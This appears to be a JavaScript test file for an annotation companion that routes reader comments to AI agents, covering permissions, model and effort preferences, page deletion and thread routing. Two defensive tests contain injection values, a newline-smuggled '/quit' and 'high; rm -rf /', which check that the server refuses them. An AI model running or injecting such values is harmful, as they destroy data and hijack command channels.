  await test('a permission request is denied at once and reported in the thread', async () => {
    const url = 'https://ledger.test/2026/permission';
    await POST(base, '/page', { url, title: 'Permission', site: 'ledger.test' });
    const before = stream.events.length;
    const responsesBefore = allLines(logFile).filter(e => e.type === 'permission_response').length;
    const t = (await POST(base, '/thread', {
      url, quote: 'worth writing up', prefix: '', suffix: '',
      msg: { text: '@claude write this up for me [mock:perm]' },
    })).json.thread;
    // "at once": with the old 120s timer this wait would expire
    await waitFor(() => allLines(logFile).filter(e => e.type === 'permission_response').length > responsesBefore,
      'an immediate answer', 2000);
    const answer = allLines(logFile).filter(e => e.type === 'permission_response').pop();
    assert.equal(answer.allow, false, 'every permission request is denied');
    const err = await waitFor(() => stream.events.slice(before)
      .find(e => e.type === 'chat' && e.kind === 'error'), 'the thread is told');
    assert.equal(err.url, url);
    assert.equal(err.target, t.id);
    assert.equal(err.error, 'claude asked to write a file — file-writing is disabled in the annotator');
    await waitFor(() => stream.events.slice(before)
      .some(e => e.kind === 'turn-end' && e.url === url), 'the turn still ends');
    const page = (await GET(base, `/page?url=${encodeURIComponent(url)}`)).json;
    assert.equal(page.threads[0].msgs.length, 2, 'and the reply still lands');
  });

  // --- reasoning effort ---------------------------------------------------
  await test('POST /effort queues the control turn and updates the picker', async () => {
    // the earlier tests left turns running; a control turn only proves it is
    // silent once nothing else is talking
    await waitFor(async () => (await GET(base, '/health')).json.queue === 0, 'the bridge to go idle');
    const before = stream.events.length;
    const sentBefore = inputs(logFile).length;
    const r = await POST(base, '/effort', { agent: 'claude', level: 'xhigh' });
    assert.deepEqual(r.json, { ok: true, queued: true, applies: 'now' });
    await waitFor(() => inputs(logFile).length > sentBefore, 'effort at the bridge');
    assert.deepEqual(inputs(logFile).slice(sentBefore), ['/effort @claude xhigh']);
    const ev = await waitFor(() => stream.events.slice(before)
      .find(e => e.type === 'models' && e.effort.current.claude === 'xhigh'), 'models event');
    assert.equal(ev.effort.current.codex, 'medium', 'codex is untouched, still at the default it was born with');
    assert.equal(ev.verbosity, 'short', 'the panel event carries verbosity too');
    assert.equal(stream.events.slice(before).filter(e => e.type === 'chat').length, 0,
      'a control turn is not a page turn');
    assert.equal((await GET(base, '/models')).json.effort.current.claude, 'xhigh');
    const n = inputs(logFile).length;
    assert.equal((await POST(base, '/effort', { agent: 'codex', level: 'ultra' })).json.ok, true);
    await waitFor(() => inputs(logFile).length > n, 'codex effort');
    assert.deepEqual(inputs(logFile).slice(n), ['/effort @codex ultra']);
    await waitFor(async () => (await GET(base, '/models')).json.effort.current.codex === 'ultra',
      'codex effort recorded');
  });

  // The complaint this answers: the pickers used to be dead until the agents
  // were awake, so the one moment you most want to choose a model — before the
  // first message — was the one moment you could not. Model and effort are
  // preferences the companion keeps; the bridge is told at every wake.
  await test('a model and an effort chosen before the agents have ever run are kept, and imposed at the first wake', async () => {
    const coldRoot = tmpRoot('prefs');
    const coldLog = path.join(coldRoot, 'bridge-log.jsonl');
    const cold = await startServer({
      root: coldRoot,
      env: {
        PLUGIN_BRIDGE_CMD: JSON.stringify([process.execPath, MOCK]),
        MOCK_BRIDGE_LOG: coldLog,
        PLUGIN_SID_WAIT_MS: '600',
      },
    });
    const url = 'https://ledger.test/2026/cold-prefs';
    assert.equal((await GET(cold.base, '/health')).json.bridge, 'stopped', 'nothing has summoned it');

    // no bridge has ever run here, so there are no lists to check against: the
    // companion stores what it is given and lets the bridge refuse at wake
    const m = await POST(cold.base, '/model', { agent: 'claude', model: 'claude-opus-5' });
    assert.deepEqual(m.json, { ok: true, queued: false, applies: 'at-wake' });
    const e = await POST(cold.base, '/effort', { agent: 'codex', level: 'max' });
    assert.deepEqual(e.json, { ok: true, queued: false, applies: 'at-wake' });
    assert.equal(fs.existsSync(coldLog), false, 'a preference must not wake the agents to store it');
    assert.equal((await GET(cold.base, '/health')).json.bridge, 'stopped');

    // and the picker reads them straight back, with the agents still asleep
    const models = (await GET(cold.base, '/models')).json;
    assert.equal(models.bridge, 'stopped');
    assert.equal(models.current.claude, 'claude-opus-5');
    assert.equal(models.effort.current.codex, 'max');
    assert.equal(models.effort.current.claude, 'medium', "the child's own default, still");
    const cfg = JSON.parse(fs.readFileSync(
      path.join(coldRoot, '.botference', 'plugin', 'config.json'), 'utf8'));
    assert.deepEqual(cfg.agents.model, { claude: 'claude-opus-5', codex: null });
    assert.deepEqual(cfg.agents.effort, { claude: null, codex: 'max' });

    // now wake it with a real comment: the preferences go in FIRST, so the very
    // turn that woke the bridge is already answered under them
    await POST(cold.base, '/page', { url, title: 'Cold Prefs', site: 'ledger.test' });
    await POST(cold.base, '/reply', { url, thread_id: '__page__', text: '@claude first thing I ask' });
    const sent = await waitFor(() => {
      const all = fs.existsSync(coldLog) ? inputs(coldLog) : [];
      return all.some(t => t.startsWith('@claude ')) ? all : null;
    }, 'the user turn to reach the bridge');
    assert.deepEqual(sent.slice(0, 2),
      ['/model @claude claude-opus-5', '/effort @codex max'],
      'both preferences, before anything else the turn needed');
    assert.ok(sent.indexOf('/project create Plugin pages') > 1, 'the bootstrap still happens, after them');
    assert.ok(sent.findIndex(t => t.startsWith('@claude ')) > sent.indexOf('/effort @codex max'),
      'and the user turn is answered with them already in force');

    // the page still got its own session out of the same wake: preferences ride
    // ahead of the choreography without disturbing it
    await waitFor(async () => {
      const page = (await GET(cold.base, `/page?url=${encodeURIComponent(url)}`)).json;
      return page && page.session_id ? page : null;
    }, "the page's own session id");
    // …and waking taught the companion the lists, so the pickers work next time
    const after = JSON.parse(fs.readFileSync(
      path.join(coldRoot, '.botference', 'plugin', 'config.json'), 'utf8'));
    assert.deepEqual(after.agents.effort_options.codex, ['low', 'medium', 'high', 'xhigh', 'max', 'ultra']);
    cold.proc.kill();
  });

  await test('a preference that a hand-edited config turned into a second command is never sent', async () => {
    const evilRoot = tmpRoot('evilprefs');
    const dir = path.join(evilRoot, '.botference', 'plugin');
    fs.mkdirSync(dir, { recursive: true });
    // config.json is a file a human can edit, and every value in it is
    // interpolated into a slash command on the bridge's stdin
    fs.writeFileSync(path.join(dir, 'config.json'), JSON.stringify({
      agents: {
        model: { claude: 'claude-opus-5\n/quit', codex: 'gpt-5.5' },
        effort: { claude: { not: 'a string' }, codex: 'high' },
        model_options: 'not a list',
      },
    }));
    const evilLog = path.join(evilRoot, 'bridge-log.jsonl');
    const evil = await startServer({
      root: evilRoot,
      env: { PLUGIN_BRIDGE_CMD: JSON.stringify([process.execPath, MOCK]), MOCK_BRIDGE_LOG: evilLog },
    });
    const url = 'https://ledger.test/2026/evil-prefs';
    const models = (await GET(evil.base, '/models')).json;
    assert.equal(models.current.claude, null, 'the smuggled newline is not a model');
    assert.equal(models.current.codex, 'gpt-5.5', 'the honest one beside it still is');
    assert.equal(models.effort.current.claude, 'medium', 'a non-string effort falls back to the default');
    assert.equal(models.options, null, 'a list that is not a list is no list at all');

    await POST(evil.base, '/page', { url, title: 'Evil Prefs', site: 'ledger.test' });
    await POST(evil.base, '/reply', { url, thread_id: '__page__', text: '@claude anything' });
    const sent = await waitFor(() => {
      const all = fs.existsSync(evilLog) ? inputs(evilLog) : [];
      return all.some(t => t.startsWith('@claude ')) ? all : null;
    }, 'the user turn to reach the bridge');
    assert.ok(!sent.some(t => t.includes('/quit')), 'nothing ever sent /quit');
    assert.deepEqual(sent.slice(0, 2), ['/model @codex gpt-5.5', '/effort @codex high'],
      'only the values that survived normalisation were imposed');
    evil.proc.kill();
  });

  await test('POST /effort refuses a bad agent and a level the bridge never offered', async () => {
    const bad = [
      { agent: 'gemini', level: 'high' },
      { agent: 'claude', level: 'high; rm -rf /' },
      { agent: 'claude', level: 'ultra' }, // a codex level, not a claude one
      { agent: 'codex', level: 'minimal' }, // gone from every current model
    ];
    for (const body of bad) {
      const r = await POST(base, '/effort', body);
      assert.equal(r.status, 400, JSON.stringify(body));
      assert.equal(r.json.ok, false);
    }
  });

  // --- reply length -------------------------------------------------------
  await test('POST /verbosity persists, broadcasts, and changes the next envelope', async () => {
    const cfgFile = path.join(root, '.botference', 'plugin', 'config.json');
    const before = stream.events.length;
    const r = await POST(base, '/verbosity', { level: 'long' });
    assert.deepEqual(r.json, { ok: true, verbosity: 'long' });
    assert.equal(JSON.parse(fs.readFileSync(cfgFile, 'utf8')).verbosity, 'long', 'written to config.json');
    const ev = await waitFor(() => stream.events.slice(before)
      .find(e => e.type === 'models' && e.verbosity === 'long'), 'models broadcast');
    assert.ok(ev.effort, 'the broadcast carries the whole panel');
    assert.equal((await GET(base, '/models')).json.verbosity, 'long');

    let from = inputs(logFile).length;
    await POST(base, '/reply', { url: PAGE1, thread_id: '__page__', text: '@claude at length please' });
    const long = await waitFor(() => inputs(logFile).slice(from)
      .find(t => t.startsWith('@claude ')), 'the long turn');
    assert.ok(long.endsWith(LEN_LONG));
    assert.ok(!long.includes('crisp sentences'), 'one length instruction, never two');

    assert.equal((await POST(base, '/verbosity', { level: 'short' })).json.verbosity, 'short');
    from = inputs(logFile).length;
    await POST(base, '/reply', { url: PAGE1, thread_id: '__page__', text: '@claude briefly then' });
    const short = await waitFor(() => inputs(logFile).slice(from)
      .find(t => t.startsWith('@claude ')), 'the short turn');
    assert.ok(short.endsWith(LEN_SHORT));
    const bad = await POST(base, '/verbosity', { level: 'epic' });
    assert.equal(bad.status, 400);
    assert.equal(JSON.parse(fs.readFileSync(cfgFile, 'utf8')).verbosity, 'short', 'a refusal changes nothing');
  });

  // --- the library: one conversation about the whole archive ---------------
  // Not a new kind of thing: a page record under a reserved url, so /reply,
  // the event stream, the index, export and delete-page all work on it as they
  // work on anything else. What is its own is the turn it sends.
  const LIB = 'bfp://library';
  await test('the library is created by the first thing said in it, with a session of its own', async () => {
    assert.deepEqual((await GET(base, `/page?url=${encodeURIComponent(LIB)}`)).json, { ok: true, page: null, turns: [] },
      'nothing exists until somebody asks something');
    const from = inputs(logFile).length;
    const r = await POST(base, '/reply',
      { url: LIB, thread_id: '__page__', text: '@claude what have I been reading about, across everything?' });
    assert.equal(r.status, 200);
    assert.equal(r.json.queued, true);

    const sent = await waitFor(() => {
      const all = inputs(logFile).slice(from);
      return all.some(t => t.includes('across everything')) ? all : null;
    }, 'the library turn');
    assert.ok(sent.includes('/new'), 'the library gets a chat of its own');
    assert.ok(sent.includes('/rename Library'), '…named Library, not after a url');

    const turn = sent.find(t => t.includes('across everything'));
    assert.ok(turn.startsWith('@claude '), 'routing is the ordinary routing');
    assert.ok(turn.includes('[the library: everything the reader has annotated]'));
    assert.ok(turn.includes(path.join(root, '.botference', 'plugin')),
      'the archive is named absolutely — the CLIs run with a different cwd');
    assert.ok(turn.includes('pages/*.json') && turn.includes('snapshots/<key>.html'),
      'both halves of the archive');
    assert.ok(/threads:\[\{quote, msgs:\[\{author, ts, text\}\], status, summary\}\]/.test(turn),
      'and the shape of what is inside them');
    assert.ok(/"resolved" \(the reader has\s+marked it handled and filed it/.test(turn),
      '…including what a resolved thread means, so the archive is not read as all-open');
    assert.ok(/Never write, create or edit a file here/.test(turn), 'reads only, said in the turn itself');
    assert.ok(!turn.includes('[web page:'), 'no page context, because there is no page');
    assert.ok(turn.endsWith(LEN_SHORT),
      "the reader's length instruction still has the last word");

    const page = await waitFor(async () => {
      const p = (await GET(base, `/page?url=${encodeURIComponent(LIB)}`)).json;
      return p && p.session_id && (p.page_chat || []).length > 1 ? p : null;
    }, 'the library session and its answer');
    assert.equal(page.title, 'Library');
    assert.deepEqual(page.page_chat.map(m => m.author), ['angadh', 'claude'],
      'the question is the reader\'s, the answer is the bot\'s');
    const pagesDir = path.join(root, '.botference', 'plugin', 'pages');
    const owners = fs.readdirSync(pagesDir)
      .map(f => JSON.parse(fs.readFileSync(path.join(pagesDir, f), 'utf8')))
      .filter(p => p.session_id === page.session_id);
    assert.equal(owners.length, 1, 'and no other page inherited that session');
    // it is an ordinary record on disk and in the index
    assert.ok(fs.existsSync(path.join(root, '.botference', 'plugin', 'pages',
      `${crypto.createHash('sha1').update(LIB).digest('hex')}.json`)));
    const row = (await GET(base, '/index')).json[crypto.createHash('sha1').update(LIB).digest('hex')];
    assert.equal(row.title, 'Library');
    assert.equal(row.has_session, true);
  });

  await test('a second question resumes the library rather than starting a new chat', async () => {
    const from = inputs(logFile).length;
    await POST(base, '/reply', { url: LIB, thread_id: '__page__', text: '@claude and what did I disagree with?' });
    const sent = await waitFor(() => {
      const all = inputs(logFile).slice(from);
      return all.some(t => t.includes('disagree with')) ? all : null;
    }, 'the second library turn');
    assert.equal(sent.filter(t => t === '/new').length, 0, 'no second chat for the same conversation');
    const turn = sent.find(t => t.includes('disagree with'));
    assert.ok(turn.includes('Earlier in this conversation:'), 'the first exchange rides along');
    assert.ok(turn.includes('what have I been reading about'), '…verbatim');
  });

  await test('the library exports as a note of its own', async () => {
    const r = await POST(base, '/export', { url: LIB, mode: 'comments' });
    assert.equal(r.status, 200);
    assert.equal(r.json.mode, 'all',
      'there is no reading to separate the conversation from, so "comments only" is not on offer');
    const note = fs.readFileSync(r.json.path, 'utf8');
    assert.match(note, /^# Library$/m);
    assert.match(note, /^## Library chat$/m, 'not "page chat" — there is no page');
    assert.match(note, /url: bfp:\/\/library/);
    assert.match(note, /across everything/);
  });

  await test('clearing the library is deleting its page, and asking again starts a fresh one', async () => {
    const r = await POST(base, '/delete-page', { url: LIB, delete_session: true });
    assert.equal(r.json.ok, true);
    assert.equal(r.json.session_deleted, true);
    // (a library turn asked earlier may still be running: `turns` says so, and
    // is not the record)
    const { turns: _running, ...gone } = (await GET(base, `/page?url=${encodeURIComponent(LIB)}`)).json;
    assert.deepEqual(gone, { ok: true, page: null });
    await POST(base, '/reply', { url: LIB, thread_id: '__page__', text: 'starting over, no bots' });
    const back = (await GET(base, `/page?url=${encodeURIComponent(LIB)}`)).json;
    assert.equal(back.title, 'Library');
    assert.deepEqual(back.page_chat.map(m => m.text), ['starting over, no bots']);
    assert.equal(back.session_id, null, 'a cleared library is a new conversation, not the old one');
  });

  // --- forgetting a page --------------------------------------------------
  await test('the index says which pages have a bot chat', async () => {
    const idx = (await GET(base, '/index')).json;
    assert.equal(idx[crypto.createHash('sha1').update(PAGE1).digest('hex')].has_session, true);
    assert.equal(idx[crypto.createHash('sha1').update(TICK_URL).digest('hex')].has_session, false);
  });

  await test('POST /delete-page forgets the page and asks a running bridge to delete the chat', async () => {
    const url = 'https://ledger.test/2026/regretted';
    await POST(base, '/page', { url, title: 'Regretted', site: 'ledger.test' });
    await POST(base, '/thread', {
      url, quote: 'a thing said', prefix: '', suffix: '', msg: { text: '@claude thoughts?' },
    });
    const sid = (await waitFor(async () => {
      const p = (await GET(base, `/page?url=${encodeURIComponent(url)}`)).json;
      return p.session_id ? p : null;
    }, 'sid capture on the regretted page')).session_id;

    const before = stream.events.length;
    const sentBefore = inputs(logFile).length;
    const r = await POST(base, '/delete-page', { url, delete_session: true });
    assert.deepEqual(r.json, { ok: true, session_deleted: true });
    await waitFor(() => inputs(logFile).slice(sentBefore).includes(`/delete ${sid}`), '/delete at the bridge');
    // the controller confirms deletions through a picker; nobody is at a
    // keyboard, so the companion must answer it
    const choice = await waitFor(() => allLines(logFile).filter(e => e.type === 'choice_response').pop(),
      'the confirm answered');
    assert.equal(choice.index, 0, 'confirmed, not cancelled');
    await waitFor(() => stream.events.slice(before).some(e => e.type === 'page' && e.url === url),
      'page invalidation');
    assert.equal((await GET(base, `/page?url=${encodeURIComponent(url)}`)).json.page, null);
    assert.equal((await GET(base, '/index')).json[crypto.createHash('sha1').update(url).digest('hex')], undefined);
    assert.equal(fs.existsSync(path.join(root, '.botference', 'plugin', 'pages',
      `${crypto.createHash('sha1').update(url).digest('hex')}.json`)), false, 'the record is gone from disk');
  });

  await test('with the bridge stopped the session file is deleted from the work dir', async () => {
    const stopRoot = tmpRoot('delstop');
    const sessions = path.join(stopRoot, 'work', 'sessions');
    fs.mkdirSync(sessions, { recursive: true });
    fs.writeFileSync(path.join(sessions, 'sess-orphan.json'), '{"session_id":"sess-orphan"}');
    const stop = await startServer({
      root: stopRoot, env: { PLUGIN_BRIDGE_CMD: JSON.stringify([process.execPath, MOCK]) },
    });
    const url = 'https://ledger.test/2026/cold-delete';
    const key = crypto.createHash('sha1').update(url).digest('hex');
    const file = path.join(stopRoot, '.botference', 'plugin', 'pages', `${key}.json`);
    await POST(stop.base, '/page', { url, title: 'Cold Delete', site: 'ledger.test' });
    const rec = JSON.parse(fs.readFileSync(file, 'utf8'));
    rec.session_id = 'sess-orphan';
    fs.writeFileSync(file, JSON.stringify(rec));

    assert.equal((await GET(stop.base, '/health')).json.bridge, 'stopped', 'nothing has summoned it');
    const r = await POST(stop.base, '/delete-page', { url, delete_session: true });
    assert.deepEqual(r.json, { ok: true, session_deleted: true });
    assert.equal(fs.existsSync(path.join(sessions, 'sess-orphan.json')), false, 'the chat is gone');
    assert.equal(fs.existsSync(file), false);
    assert.equal((await GET(stop.base, '/health')).json.bridge, 'stopped', 'and no bridge was started for it');

    // a page with no session at all, and a session file that never existed
    await POST(stop.base, '/page', { url: `${url}-2`, title: 'Cold Delete 2', site: 'ledger.test' });
    const plain = await POST(stop.base, '/delete-page', { url: `${url}-2`, delete_session: true });
    assert.deepEqual(plain.json, { ok: true, session_deleted: false });
    assert.equal((await POST(stop.base, '/delete-page', { url })).status, 404, 'gone means gone');
    stop.proc.kill();
  });

  await test('a session two pages claim is never deleted', async () => {
    const sharedRoot = tmpRoot('shared');
    const shared = await startServer({ root: sharedRoot });
    const urls = ['https://ledger.test/2026/twin-a', 'https://ledger.test/2026/twin-b'];
    for (const u of urls) {
      await POST(shared.base, '/page', { url: u, title: `Twin ${u.slice(-1)}`, site: 'ledger.test' });
      const f = path.join(sharedRoot, '.botference', 'plugin', 'pages',
        `${crypto.createHash('sha1').update(u).digest('hex')}.json`);
      const rec = JSON.parse(fs.readFileSync(f, 'utf8'));
      rec.session_id = 'sess-shared';
      fs.writeFileSync(f, JSON.stringify(rec));
    }
    const r = await POST(shared.base, '/delete-page', { url: urls[0], delete_session: true });
    assert.equal(r.status, 409);
    assert.match(r.json.error, /also claimed by/);
    assert.ok((await GET(shared.base, `/page?url=${encodeURIComponent(urls[0])}`)).json.url,
      'the page survives a refused delete');
    // the page alone can still go; the chat behind it is what was protected
    const keep = await POST(shared.base, '/delete-page', { url: urls[0] });
    assert.deepEqual(keep.json, { ok: true, session_deleted: false });
    assert.equal((await GET(shared.base, `/page?url=${encodeURIComponent(urls[0])}`)).json.page, null);
    shared.proc.kill();
  });

  // --- which python, and there was more than one answer -------------------
  // The bug: two features each invented an env var for "the interpreter", and
  // neither read the other's. A reader on a venv who exported
  // BOTFERENCE_PYTHON_BIN got the bridge on their python and every /run block
  // on the system's, silently. Both names are read in both places now.
  {
    const run = await import(path.join(PLUGIN_DIR, 'run.mjs'));
    const saved = [process.env.PLUGIN_PYTHON, process.env.BOTFERENCE_PYTHON_BIN];
    const set = (a, b) => {
      if (a === undefined) delete process.env.PLUGIN_PYTHON; else process.env.PLUGIN_PYTHON = a;
      if (b === undefined) delete process.env.BOTFERENCE_PYTHON_BIN;
      else process.env.BOTFERENCE_PYTHON_BIN = b;
    };

    await test('pythonBin: neither set is the system python', () => {
      set(undefined, undefined);
      assert.equal(run.pythonBin(), 'python3');
    });
    await test('pythonBin: either name alone is honoured', () => {
      set('/venv/bin/python', undefined);
      assert.equal(run.pythonBin(), '/venv/bin/python');
      set(undefined, '/pyenv/shims/python');
      assert.equal(run.pythonBin(), '/pyenv/shims/python',
        'the bridge\'s variable reaches /run too — this is the bug');
    });
    await test('pythonBin: the local name wins when both are set', () => {
      set('/a/python', '/b/python');
      assert.equal(run.pythonBin(), '/a/python');
    });
    set(saved[0], saved[1]);
  }

  // --- a thread remembers who it is talking to ---------------------------
  // The complaint this answers: tag @claude in the first comment, ask the
  // follow-up without retyping the tag, and the follow-up used to become a
  // note to self. A thread now has an ADDRESS — chat.stickyRoute — and an
  // untagged message in it goes there. Its own server, because these assert on
  // what reached the bridge.
  {
    const chat = await import(path.join(PLUGIN_DIR, 'chat.mjs'));

    await test('stickyRoute: an empty thread is addressed to nobody', () => {
      assert.equal(chat.stickyRoute([]), '');
      assert.equal(chat.stickyRoute(undefined), '');
      assert.equal(chat.stickyRoute([{ author: 'angadh', text: 'a note' }]), '');
    });

    await test('stickyRoute: the reader\'s last tag is the address', () => {
      assert.equal(chat.stickyRoute([
        { author: 'angadh', text: '@claude what is this?' },
        { author: 'claude', text: 'a truss' },
      ]), '@claude ');
      // an EARLIER tag never wins: the last word is the address
      assert.equal(chat.stickyRoute([
        { author: 'angadh', text: '@claude what is this?' },
        { author: 'angadh', text: '@codex you have a look' },
      ]), '@codex ');
      // both tagged, or @all, is the room
      assert.equal(chat.stickyRoute([{ author: 'a', text: '@claude @codex both' }]), '@all ');
    });

    await test('stickyRoute: a bot\'s tag and a tools line claim nothing', () => {
      assert.equal(chat.stickyRoute([
        { author: 'angadh', text: '@claude take this' },
        { author: 'claude', text: '@codex, over to you' },
      ]), '@claude ', 'a hand-off a bot invented is not the reader\'s address');
      assert.equal(chat.stickyRoute([
        { author: 'angadh', text: '@codex take this' },
        { author: 'codex', kind: 'tools', text: 'Read @claude/notes.md' },
      ]), '@codex ');
    });

    await test('stickyRoute: a message addressed by a PILL counts, having no tag to read', () => {
      assert.equal(chat.stickyRoute([
        { author: 'angadh', text: 'a plain question', route: '@codex ' },
      ]), '@codex ');
      // the words still outrank the stamp on the same message
      assert.equal(chat.stickyRoute([
        { author: 'angadh', text: '@claude actually you', route: '@codex ' },
      ]), '@claude ');
      // and Note — a message stamped with nothing — ends the conversation
      assert.equal(chat.stickyRoute([
        { author: 'angadh', text: '@claude take this' },
        { author: 'angadh', text: 'just a note now' },
      ]), '', 'a message with neither tag nor stamp is addressed to nobody');
    });

    await test('routeOf: a hint only ever fills in for a message that tagged nobody', () => {
      assert.equal(chat.routeOf('a plain question', false, '@codex '), '@codex ');
      assert.equal(chat.routeOf('@claude a tagged one', false, '@codex '), '@claude ',
        'the sentence the reader wrote is the later word');
      assert.equal(chat.routeOf('a plain question', true, '@codex '), '@all ',
        'and forceAll/untaggedAll still outranks both');
      assert.deepEqual(chat.routedAgents('a plain question', false, '@codex '), ['codex']);
    });

    const stickyRoot = tmpRoot('sticky');
    const stickyLog = path.join(stickyRoot, 'bridge-log.jsonl');
    const sticky = await startServer({
      root: stickyRoot,
      env: {
        PLUGIN_BRIDGE_CMD: JSON.stringify([process.execPath, MOCK]),
        MOCK_BRIDGE_LOG: stickyLog, MOCK_TURN_DELAY_MS: '80', PLUGIN_SID_WAIT_MS: '400',
      },
    });
    const SU = 'https://ledger.test/2026/sticky-threads';
    await POST(sticky.base, '/page', { url: SU, title: 'Sticky threads', site: 'ledger.test' });
    const sent = () => inputs(stickyLog);
    const turnFor = async needle => {
      await waitFor(() => sent().some(t => t.includes(needle)), `the turn saying ${needle}`);
      return sent().find(t => t.includes(needle));
    };

    let stickyThread = null;
    await test('a thread opened with @claude summons claude, as it always did', async () => {
      fs.writeFileSync(stickyLog, '');
      const r = await POST(sticky.base, '/thread', {
        url: SU, quote: 'the truss, not the hull', msg: { text: '@claude why the truss?' },
      });
      assert.equal(r.json.queued, true);
      stickyThread = r.json.thread.id;
      assert.ok((await turnFor('why the truss?')).startsWith('@claude '));
    });

    await test('…and the UNTAGGED follow-up in that thread goes to claude too', async () => {
      fs.writeFileSync(stickyLog, '');
      const r = await POST(sticky.base, '/reply',
        { url: SU, thread_id: stickyThread, text: 'and the second half?' });
      assert.equal(r.json.queued, true, 'the follow-up is not a note to self');
      const turn = await turnFor('and the second half?');
      assert.ok(turn.startsWith('@claude '), `the thread\'s address held — got ${JSON.stringify(turn.slice(0, 40))}`);
      // the reader's own words are untouched: the prefix is the envelope's
      assert.ok(/and the second half\?/.test(turn));
    });

    await test('a new tag re-aims the thread, and the next untagged message follows it', async () => {
      fs.writeFileSync(stickyLog, '');
      await POST(sticky.base, '/reply',
        { url: SU, thread_id: stickyThread, text: '@codex your turn on this' });
      assert.ok((await turnFor('your turn on this')).startsWith('@codex '));
      fs.writeFileSync(stickyLog, '');
      await POST(sticky.base, '/reply', { url: SU, thread_id: stickyThread, text: 'and after that?' });
      const turn = await turnFor('and after that?');
      assert.ok(turn.startsWith('@codex '), `the last word is the address — got ${JSON.stringify(turn.slice(0, 40))}`);
    });

    await test('a bot answering in the thread never re-aims it', async () => {
      fs.writeFileSync(stickyLog, '');
      await waitFor(async () => {
        const p = (await GET(sticky.base, `/page?url=${encodeURIComponent(SU)}`)).json;
        const t = (p.threads || []).find(x => x.id === stickyThread);
        return (t.msgs || []).some(m => m.author === 'codex');
      }, 'codex to have replied in the thread');
      fs.writeFileSync(stickyLog, '');
      await POST(sticky.base, '/reply', { url: SU, thread_id: stickyThread, text: 'one more thing' });
      assert.ok((await turnFor('one more thing')).startsWith('@codex '));
    });

    await test('the Note pill sends to nobody, and unsticks the thread', async () => {
      fs.writeFileSync(stickyLog, '');
      const r = await POST(sticky.base, '/reply',
        { url: SU, thread_id: stickyThread, text: 'remember to check the source', route: 'none' });
      assert.equal(r.status, 200);
      assert.ok(!r.json.queued, 'Note is a real choice, and it summons nobody');
      await sleep(300);
      assert.equal(sent().length, 0, 'and no turn was sent');
      // …and the thread's address is now nobody, so the NEXT untagged message
      // is a note too: this is how a reader steps out of a conversation
      const again = await POST(sticky.base, '/reply',
        { url: SU, thread_id: stickyThread, text: 'and check the other one' });
      assert.ok(!again.json.queued);
      await sleep(300);
      assert.equal(sent().length, 0);
    });

    await test('a pill addresses a message with no tag in it, and sticks', async () => {
      fs.writeFileSync(stickyLog, '');
      const r = await POST(sticky.base, '/reply',
        { url: SU, thread_id: stickyThread, text: 'what about the mass budget?', route: 'claude' });
      assert.equal(r.json.queued, true);
      const turn = await turnFor('what about the mass budget?');
      assert.ok(turn.startsWith('@claude '), 'the pill routed it');
      assert.ok(!/@claude what about/.test(turn), 'and nothing was typed into the reader\'s words');
      // the record remembers where it went, which is what makes it stick
      const p = (await GET(sticky.base, `/page?url=${encodeURIComponent(SU)}`)).json;
      const t = (p.threads || []).find(x => x.id === stickyThread);
      const mine = (t.msgs || []).filter(m => m.text === 'what about the mass budget?');
      assert.equal(mine.length, 1);
      assert.equal(mine[0].route, '@claude ');
      fs.writeFileSync(stickyLog, '');
      await POST(sticky.base, '/reply', { url: SU, thread_id: stickyThread, text: 'in kilos, please' });
      assert.ok((await turnFor('in kilos, please')).startsWith('@claude '));
    });

    await test('a tag in the words beats the pill beside them', async () => {
      fs.writeFileSync(stickyLog, '');
      await POST(sticky.base, '/reply',
        { url: SU, thread_id: stickyThread, text: '@codex on second thoughts', route: 'claude' });
      const turn = await turnFor('on second thoughts');
      assert.ok(turn.startsWith('@codex '), `the sentence is the later word — got ${JSON.stringify(turn.slice(0, 40))}`);
    });

    await test('a pill on the FIRST comment opens the thread already addressed', async () => {
      fs.writeFileSync(stickyLog, '');
      const r = await POST(sticky.base, '/thread', {
        url: SU, quote: 'the second stage', msg: { text: 'is this figure right?' }, route: 'codex',
      });
      assert.equal(r.json.queued, true, 'a pill summons without a tag');
      assert.ok((await turnFor('is this figure right?')).startsWith('@codex '));
      fs.writeFileSync(stickyLog, '');
      await POST(sticky.base, '/reply', { url: SU, thread_id: r.json.thread.id, text: 'and the units?' });
      assert.ok((await turnFor('and the units?')).startsWith('@codex '));
    });

    await test('a thread nobody ever addressed is still a notebook', async () => {
      fs.writeFileSync(stickyLog, '');
      const r = await POST(sticky.base, '/thread', {
        url: SU, quote: 'the hull', msg: { text: 'check this later' },
      });
      assert.ok(!r.json.queued);
      await POST(sticky.base, '/reply', { url: SU, thread_id: r.json.thread.id, text: 'still thinking' });
      await sleep(300);
      assert.equal(sent().length, 0, 'no tag, no pill, no history: no bots');
    });

    // PAGE CHAT has the same memory now (2026-09-04). It used to be excluded,
    // and what that cost was the tag: every page-chat question to one bot had
    // to carry "@claude" again or fall back to nobody.
    await test('PAGE CHAT remembers who it is talking to, exactly as a thread does', async () => {
      fs.writeFileSync(stickyLog, '');
      await POST(sticky.base, '/reply', { url: SU, thread_id: '__page__', text: '@claude a page question' });
      assert.ok((await turnFor('a page question')).startsWith('@claude '));
      fs.writeFileSync(stickyLog, '');
      const r = await POST(sticky.base, '/reply', { url: SU, thread_id: '__page__', text: 'and a plain one' });
      assert.equal(r.json.queued, true, 'the untagged follow-up is not a note to self');
      const plain = await turnFor('and a plain one');
      assert.ok(plain.startsWith('@claude '), `the page chat's address held — got ${JSON.stringify(plain.slice(0, 40))}`);
      assert.ok(!/@claude and a plain one/.test(plain), 'and the reader\'s words are untouched');
    });

    await test('…and a route on the wire aims it, and sticks', async () => {
      fs.writeFileSync(stickyLog, '');
      const forced = await POST(sticky.base, '/reply',
        { url: SU, thread_id: '__page__', text: 'and now this one', route: 'codex' });
      assert.equal(forced.json.queued, true);
      assert.ok((await turnFor('and now this one')).startsWith('@codex '), 'the pill routed it');
      const p = (await GET(sticky.base, `/page?url=${encodeURIComponent(SU)}`)).json;
      const mine = (p.page_chat || []).filter(m => m.text === 'and now this one');
      assert.equal(mine.length, 1);
      assert.equal(mine[0].route, '@codex ', 'the record remembers where it went');
      // a bot's own answer in the page chat is not the reader re-aiming it
      await waitFor(async () => {
        const q = (await GET(sticky.base, `/page?url=${encodeURIComponent(SU)}`)).json;
        return (q.page_chat || []).some(m => m.author === 'codex');
      }, 'codex to have answered in the page chat');
      fs.writeFileSync(stickyLog, '');
      await POST(sticky.base, '/reply', { url: SU, thread_id: '__page__', text: 'one more page thing' });
      assert.ok((await turnFor('one more page thing')).startsWith('@codex '));
    });

    // NO NOTE IN PAGE CHAT (2026-11-06). Page chat is talking to the bots: a
